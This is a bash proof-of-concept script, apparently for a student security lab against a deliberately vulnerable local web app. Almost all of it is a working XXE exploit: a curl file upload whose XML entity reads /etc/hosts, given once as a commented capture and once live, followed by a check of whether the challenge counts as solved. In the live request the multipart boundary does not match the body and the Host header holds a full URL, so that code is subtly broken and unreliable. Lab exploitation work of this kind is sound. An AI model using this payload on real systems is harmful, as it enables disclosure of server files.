# ds-<NIM> — PoC otomatis untuk <challenge>
set -e
BASE="http://localhost:3000"

# ...kirim request eksploit (payload ber-watermark ds-<NIM>)...

# curl --path-as-is -i -s -k -X $'POST' \
#     -H $'Host: localhost:3000' -H $'sec-ch-ua-platform: \"Windows\"' -H $'Authorization: Bearer null' -H $'Accept-Language: en-US,en;q=0.9' -H $'sec-ch-ua: \"Not:A-Brand\";v=\"8\", \"Chromium\";v=\"156\"' -H $'Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryitVgBqOi5uHCWxa1' -H $'sec-ch-ua-mobile: ?0' -H $'User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/156.0.0.0 Safari/537.36' -H $'Accept: */*' -H $'Origin: http://localhost:3000' -H $'Sec-Fetch-Site: same-origin' -H $'Sec-Fetch-Mode: cors' -H $'Sec-Fetch-Dest: empty' -H $'Referer: http://localhost:3000/' -H $'Accept-Encoding: gzip, deflate, br' -H $'Connection: keep-alive' \
#     -b $'language=en; welcomebanner_status=dismiss; continueCode=maDw1Lv7P4OqQ6EDJwz35Vg8XBADrCrS4pGRebjKlr2o9NYaMkxmZpyWnOv1; cookieconsent_status=dismiss' \
#     --data-binary $'------WebKitFormBoundaryitVgBqOi5uHCWxa1\x0d\x0aContent-Disposition: form-data; name=\"file\"; filename=\"payload2.xml\"\x0d\x0aContent-Type: application/x-zip-compressed\x0d\x0a\x0d\x0a<?xml version=\"1.0\" encoding=\"UTF-8\"?>\x0d\x0a<!DOCTYPE foo [\x0d\x0a  <!ELEMENT foo ANY >\x0d\x0a  <!ENTITY xxe SYSTEM \"file:////etc/hosts\">\x0d\x0a]>\x0d\x0a<trades>\x0d\x0a  <metadata>\x0d\x0a    <trader>\x0d\x0a      <foo>&xxe;</foo>\x0d\x0a      <!-- ds-245150200111024 -->\x0d\x0a    </trader>\x0d\x0a  </metadata>\x0d\x0a</trades>\x0d\x0a\x0d\x0a------WebKitFormBoundaryitVgBqOi5uHCWxa1--\x0d\x0a' \
#     $'http://localhost:3000/file-upload'

curl --path-as-is -i -s -k -X POST \
    -H "Host: ${BASE}" \
    -H 'Content-Type: multipart/form-data; boundary=----WebKitFormBoundarylLpAOYwQZkynZrPK' \
    -b 'language=en; welcomebanner_status=dismiss' \
     --data-binary $'------WebKitFormBoundaryitVgBqOi5uHCWxa1\x0d\x0aContent-Disposition: form-data; name=\"file\"; filename=\"payload2.xml\"\x0d\x0aContent-Type: application/x-zip-compressed\x0d\x0a\x0d\x0a<?xml version=\"1.0\" encoding=\"UTF-8\"?>\x0d\x0a<!DOCTYPE foo [\x0d\x0a  <!ELEMENT foo ANY >\x0d\x0a  <!ENTITY xxe SYSTEM \"file:////etc/hosts\">\x0d\x0a]>\x0d\x0a<trades>\x0d\x0a  <metadata>\x0d\x0a    <trader>\x0d\x0a      <foo>&xxe;</foo>\x0d\x0a      <!-- ds-245150200111024 -->\x0d\x0a    </trader>\x0d\x0a  </metadata>\x0d\x0a</trades>\x0d\x0a\x0d\x0a------WebKitFormBoundaryitVgBqOi5uHCWxa1--\x0d\x0a' \
    "${BASE}/file-upload"

echo "=============================STATUS============================="
solved=$(curl -s "$BASE/api/Challenges/?key=xxeFileDisclosureChallenge" | grep -o '"solved":[a-z]*')
echo "$solved"
# exit 0 bila masih rentan (solved:true), exit 1 bila sudah aman
[ "$solved" = '"solved":true' ]